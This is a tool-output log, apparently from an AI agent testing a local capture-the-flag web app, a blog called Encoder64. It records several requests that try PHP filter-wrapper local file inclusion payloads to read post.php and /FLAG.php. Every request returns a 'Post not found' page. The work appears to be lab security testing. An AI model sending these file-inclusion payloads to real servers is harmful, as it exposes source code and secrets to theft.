HTTPS: false
Status: 200
Size: 5326 bytes
Duration: 25ms
request #2 packet (preview):
GET /post.php?id=php%3A%2F%2Ffilter%2Fread%3Dconvert.base64-encode%2Fresource%3Dpost.php HTTP/1.1
Host: 127.0.0.1:32857
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-4179418900.txt
Response (truncated):
HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 04:22:36 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 5326

<p>Post not found.</p>
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF8">
    <title>Encoder64 Blog | Post not found</title>
    <link href="https://cdn.jsdelivr.net/npm/bootstrap@5.3.0/dist/css/bootstrap.min.css" rel="stylesheet">
</head>
<body>
    <!-- Navigation Bar -->
    <nav class="navbar navbar-expand-lg navbar-light bg-light">
    <div class="container">
        <!-- Navbar content split into two halves with flexbox -->
        <div class="d-flex justify-content-between w-100">
            <!-- Left side with "Encoder64 Blog" -->
            <a class="navbar-brand" href="/index.php">Encoder64 Blog</a>

            <!-- Right side with navigation links and toggler button -->
            <div>
                <button class="navbar-toggler" type="button" data-bs-toggle="collapse" data-bs-target="#navbarNavAltMarkup" aria-controls="navbarNavAltMarkup" aria-expanded="false" aria-label="Toggle navigation">
                    <span class="navbar-toggler-icon"></span>
                </button>
                <div class="collapse navbar-collapse justify-content-end" id="navbarNavAltMarkup">
                    <div class="navbar-nav">
                        <a class="nav-link active" aria-current="page" href="/index.php">Home</a>
                        <a class="nav-link" href="/about.php">About</a>
                        <a class="nav-link" href="/contact.php">Contact</a>
                    </div>
                </div>
            </div>
        </div>
    </div>
</nav>

    <!-- Header with Featured Post -->
    <header class="py-5 bg-light border-bottom mb-4">
        <div class="container">
            <div class="text-center my-5">
                <h1 class="fw-bolder">
                    Post not found                </h1>
                <p class="lead mb-3">
                    --                </p>
            </div>
            <div class="text-center mt-4">
                <a href="index.php" class="btn btn-primary btn-lg">Back to Home</a>
            </div>
        </div>
    </header>

    <!-- Main Content Section -->
    <div class="container">
        <div class="row">
            <!-- Blog Entries Column -->
            <div class="col-md-8">
                            </div>

            <!-- Sidebar Widgets Column -->
            <div class="col-md-4">
    <!-- Search Widget -->
    <div class="card my-4">
        <h5 class="card-header">Search</h5>
        <div class="card-body">
            <div class="input-group">
                <input type="text" class="form-control" placeholder="Search for...">
                <span class="input-group-append">
                    <button class="btn btn-secondary" type="button">Go!</button>
                </span>
            </div>
        </div>
    </div>

    <!-- Categories Widget -->
    <div class="card my-4">
        <h5 class="card-header">Categories</h5>
        <div class="card-body">
            <div class="row">
                <div class="col-lg-6">
                    <ul class="list-unstyled mb-0">
                        <li><a href="#">Web Design</a></li>
                        <li><a href="#">HTML</a></li>
                        <li><a href="#">Freebies</a></li>
                    </ul>
                </div>
                <div class="col-lg-6">
                    <ul class="list-unstyled mb-0">
                        <li><a href="#">JavaScript</a></li>
                        <li><a href="#">CSS</a></li>
                        <li><a href="#">Tutorials</a></li>
                    </ul>
                </div>
            </div>
        </div>
    </div>

    <!-- Side Widget -->
    <div class="card my-4">
        <h5 class="card-header">Live Visitors</h5>
        <div class="card-body">
            <h6>Current Live Visitors: <span id="visitorCount">0</span></h6>
            <p>Top Countries:</p>
            <ul id

--- Request #3 ---
URL: http://127.0.0.1:32857/post.php?id=php%3A%2F%2Ffilter%2Fread%3Dconvert.base64-encode%2Fresource%3D%2Fvar%2Fwww%2Fhtml%2Fpost.php
Path: /post.php?id=php%3A%2F%2Ffilter%2Fread%3Dconvert.base64-encode%2Fresource%3D%2Fvar%2Fwww%2Fhtml%2Fpost.php
HTTPS: false
Status: 200
Size: 5326 bytes
Duration: 20ms
request #3 packet (preview):
GET /post.php?id=php%3A%2F%2Ffilter%2Fread%3Dconvert.base64-encode%2Fresource%3D%2Fvar%2Fwww%2Fhtml%2Fpost.php HTTP/1.1
Host: 127.0.0.1:32857
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-2167318482.txt
Response (truncated):
HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 04:22:36 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 5326

<p>Post not found.</p>
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF8">
    <title>Encoder64 Blog | Post not found</title>
    <link href="https://cdn.jsdelivr.net/npm/bootstrap@5.3.0/dist/css/bootstrap.min.css" rel="stylesheet">
</head>
<body>
    <!-- Navigation Bar -->
    <nav class="navbar navbar-expand-lg navbar-light bg-light">
    <div class="container">
        <!-- Navbar content split into two halves with flexbox -->
        <div class="d-flex justify-content-between w-100">
            <!-- Left side with "Encoder64 Blog" -->
            <a class="navbar-brand" href="/index.php">Encoder64 Blog</a>

            <!-- Right side with navigation links and toggler button -->
            <div>
                <button class="navbar-toggler" type="button" data-bs-toggle="collapse" data-bs-target="#navbarNavAltMarkup" aria-controls="navbarNavAltMarkup" aria-expanded="false" aria-label="Toggle navigation">
                    <span class="navbar-toggler-icon"></span>
                </button>
                <div class="collapse navbar-collapse justify-content-end" id="navbarNavAltMarkup">
                    <div class="navbar-nav">
                        <a class="nav-link active" aria-current="page" href="/index.php">Home</a>
                        <a class="nav-link" href="/about.php">About</a>
                        <a class="nav-link" href="/contact.php">Contact</a>
                    </div>
                </div>
            </div>
        </div>
    </div>
</nav>

    <!-- Header with Featured Post -->
    <header class="py-5 bg-light border-bottom mb-4">
        <div class="container">
            <div class="text-center my-5">
                <h1 class="fw-bolder">
                    Post not found                </h1>
                <p class="lead mb-3">
                    --                </p>
            </div>
            <div class="text-center mt-4">
                <a href="index.php" class="btn btn-primary btn-lg">Back to Home</a>
            </div>
        </div>
    </header>

    <!-- Main Content Section -->
    <div class="container">
        <div class="row">
            <!-- Blog Entries Column -->
            <div class="col-md-8">
                            </div>

            <!-- Sidebar Widgets Column -->
            <div class="col-md-4">
    <!-- Search Widget -->
    <div class="card my-4">
        <h5 class="card-header">Search</h5>
        <div class="card-body">
            <div class="input-group">
                <input type="text" class="form-control" placeholder="Search for...">
                <span class="input-group-append">
                    <button class="btn btn-secondary" type="button">Go!</button>
                </span>
            </div>
        </div>
    </div>

    <!-- Categories Widget -->
    <div class="card my-4">
        <h5 class="card-header">Categories</h5>
        <div class="card-body">
            <div class="row">
                <div class="col-lg-6">
                    <ul class="list-unstyled mb-0">
                        <li><a href="#">Web Design</a></li>
                        <li><a href="#">HTML</a></li>
                        <li><a href="#">Freebies</a></li>
                    </ul>
                </div>
                <div class="col-lg-6">
                    <ul class="list-unstyled mb-0">
                        <li><a href="#">JavaScript</a></li>
                        <li><a href="#">CSS</a></li>
                        <li><a href="#">Tutorials</a></li>
                    </ul>
                </div>
            </div>
        </div>
    </div>

    <!-- Side Widget -->
    <div class="card my-4">
        <h5 class="card-header">Live Visitors</h5>
        <div class="card-body">
            <h6>Current Live Visitors: <span id="visitorCount">0</span></h6>
            <p>Top Countries:</p>
            <ul id

--- Request #4 ---
URL: http://127.0.0.1:32857/post.php?id=php%3A%2F%2Ffilter%2Fread%3Dconvert.base64-encode%2Fresource%3D%2FFLAG.php
Path: /post.php?id=php%3A%2F%2Ffilter%2Fread%3Dconvert.base64-encode%2Fresource%3D%2FFLAG.php
HTTPS: false
Status: 200
Size: 5326 bytes
Duration: 13ms
request #4 packet (preview):
GET /post.php?id=php%3A%2F%2Ffilter%2Fread%3Dconvert.base64-encode%2Fresource%3D%2FFLAG.php HTTP/1.1
Host: 127.0.0.1:32857
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1833353746.txt
Response (truncated):
HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 04:22:36 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 5326

<p>Post not found.</p>
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF8">
    <title>Encoder64 Blog | Post not found</title>
    <link href="https://cdn.jsdelivr.net/npm/bootstrap@5.3.0/dist/css/bootstrap.min.css" rel="stylesheet">
</head>
<body>
    <!-- Navigation Bar -->
    <nav class="navbar navbar-expand-lg navbar-light bg-light">
    <div class="container">
        <!-- Navbar content split into two halves with flexbox -->
        <div class="d-flex justify-content-between w-100">
            <!-- Left side with "Encoder64 Blog" -->
            <a class="navbar-brand" href="/index.php">Encoder64 Blog</a>

            <!-- Right side with navigation links and toggler button -->
            <div>
                <button class="navbar-toggler" type="button" data-bs-toggle="collapse" data-bs-target="#navbarNavAltMarkup" aria-controls="navbarNavAltMarkup" aria-expanded="false" aria-label="Toggle navigation">
                    <span class="navbar-toggler-icon"></span>
                </button>
                <div class="collapse navbar-collapse justify-content-end" id="navbarNavAltMarkup">
                    <div class="navbar-nav">
                        <a class="nav-link active" aria-current="page" href="/index.php">Home</a>
                        <a class="nav-link" href="/about.php">About</a>
                        <a class="nav-link" href="/contact.php">Contact</a>
                    </div>
                </div>
            </div>
        </div>
    </div>
</nav>

    <!-- Header with Featured Post -->
    <header class="py-5 bg-light border-bottom mb-4">
        <div class="container">
            <div class="text-center my-5">
                <h1 class="fw-bolder">
                    Post not found                </h1>
                <p class="lead mb-3">
                    --                </p>
            </div>
            <div class="text-center mt-4">
                <a href="index.php" class="btn btn-primary btn-lg">Back to Home</a>
            </div>
        </div>
    </header>

    <!-- Main Content Section -->
    <div class="container">
        <div class="row">
            <!-- Blog Entries Column -->
            <div class="col-md-8">
                            </div>

            <!-- Sidebar Widgets Column -->
            <div class="col-md-4">
    <!-- Search Widget -->
    <div class="card my-4">
        <h5 class="card-header">Search</h5>
        <div class="card-body">
            <div class="input-group">
                <input type="text" class="form-control" placeholder="Search for...">
                <span class="input-group-append">
                    <button class="btn btn-secondary" type="button">Go!</button>
                </span>
            </div>
        </div>
    </div>

    <!-- Categories Widget -->
    <div class="card my-4">
        <h5 class="card-header">Categories</h5>
        <div class="card-body">
            <div class="row">
                <div class="col-lg-6">
                    <ul class="list-unstyled mb-0">
                        <li><a href="#">Web Design</a></li>
                        <li><a href="#">HTML</a></li>
                        <li><a href="#">Freebies</a></li>
                    </ul>
                </div>
                <div class="col-lg-6">
                    <ul class="list-unstyled mb-0">
                        <li><a href="#">JavaScript</a></li>
                        <li><a href="#">CSS</a></li>
                        <li><a href="#">Tutorials</a></li>
                    </ul>
                </div>
            </div>
        </div>
    </div>

    <!-- Side Widget -->
    <div class="card my-4">
        <h5 class="card-header">Live Visitors</h5>
        <div class="card-body">
            <h6>Current Live Visitors: <span id="visitorCount">0</span></h6>
            <p>Top Countries:</p>
            <ul id

=== Results Summary Table ===
Index | Path | Status | Size | Duration | Filter
1 | /post.php?id=EternalBlue.php | 200 | 7322 | 4ms | 
2 | /post.php?id=php%3A%2F%2Ffilter%2Fread%3Dconvert.base64-encode%2Fresource%3Dpost.php | 200 | 5326 | 25ms | 
3 | /post.php?id=php%3A%2F%2Ffilter%2Fread%3Dconvert.base64-encode%2Fresource%3D%2Fvar%2Fwww%2Fhtml%2Fpost.php | 200 | 5326 | 20ms | 
4 | /post.php?id=php%3A%2F%2Ffilter%2Fread%3Dconvert.base64-encode%2Fresource%3D%2FFLAG.php | 200 | 5326 | 13ms | 

[info] multi-packet summary: requests=4, sent=4, responses=4, filtered=0, errors=0, status=map[200:4]


ARTIFACT:
- combined: /home/djx/Agent/Graduation project/.yakit-profile/aispace/1477_session_20261204_97428/task_react-http12700132857youve_discovere-3MrBcVFI/tool_calls/5_do_http_request_lfi_baseline_and_filter_post/combined_output.txt
- result: /home/djx/Agent/Graduation project/.yakit-profile/aispace/1477_session_20261204_97428/task_react-http12700132857youve_discovere-3MrBcVFI/tool_calls/5_do_http_request_lfi_baseline_and_filter_post/result.json
``````````

## Artifact Files

- [Combined output](/home/djx/Agent/Graduation project/.yakit-profile/aispace/1477_session_20261204_97428/task_react-http12700132857youve_discovere-3MrBcVFI/tool_calls/5_do_http_request_lfi_baseline_and_filter_post/combined_output.txt)
- [Stdout](/home/djx/Agent/Graduation project/.yakit-profile/aispace/1477_session_20261204_97428/task_react-http12700132857youve_discovere-3MrBcVFI/tool_calls/5_do_http_request_lfi_baseline_and_filter_post/stdout.txt)
- [Stderr](/home/djx/Agent/Graduation project/.yakit-profile/aispace/1477_session_20261204_97428/task_react-http12700132857youve_discovere-3MrBcVFI/tool_calls/5_do_http_request_lfi_baseline_and_filter_post/stderr.txt)
- [Result](/home/djx/Agent/Graduation project/.yakit-profile/aispace/1477_session_20261204_97428/task_react-http12700132857youve_discovere-3MrBcVFI/tool_calls/5_do_http_request_lfi_baseline_and_filter_post/result.json)
- [Manifest](/home/djx/Agent/Graduation project/.yakit-profile/aispace/1477_session_20261204_97428/task_react-http12700132857youve_discovere-3MrBcVFI/tool_calls/5_do_http_request_lfi_baseline_and_filter_post/manifest.json)
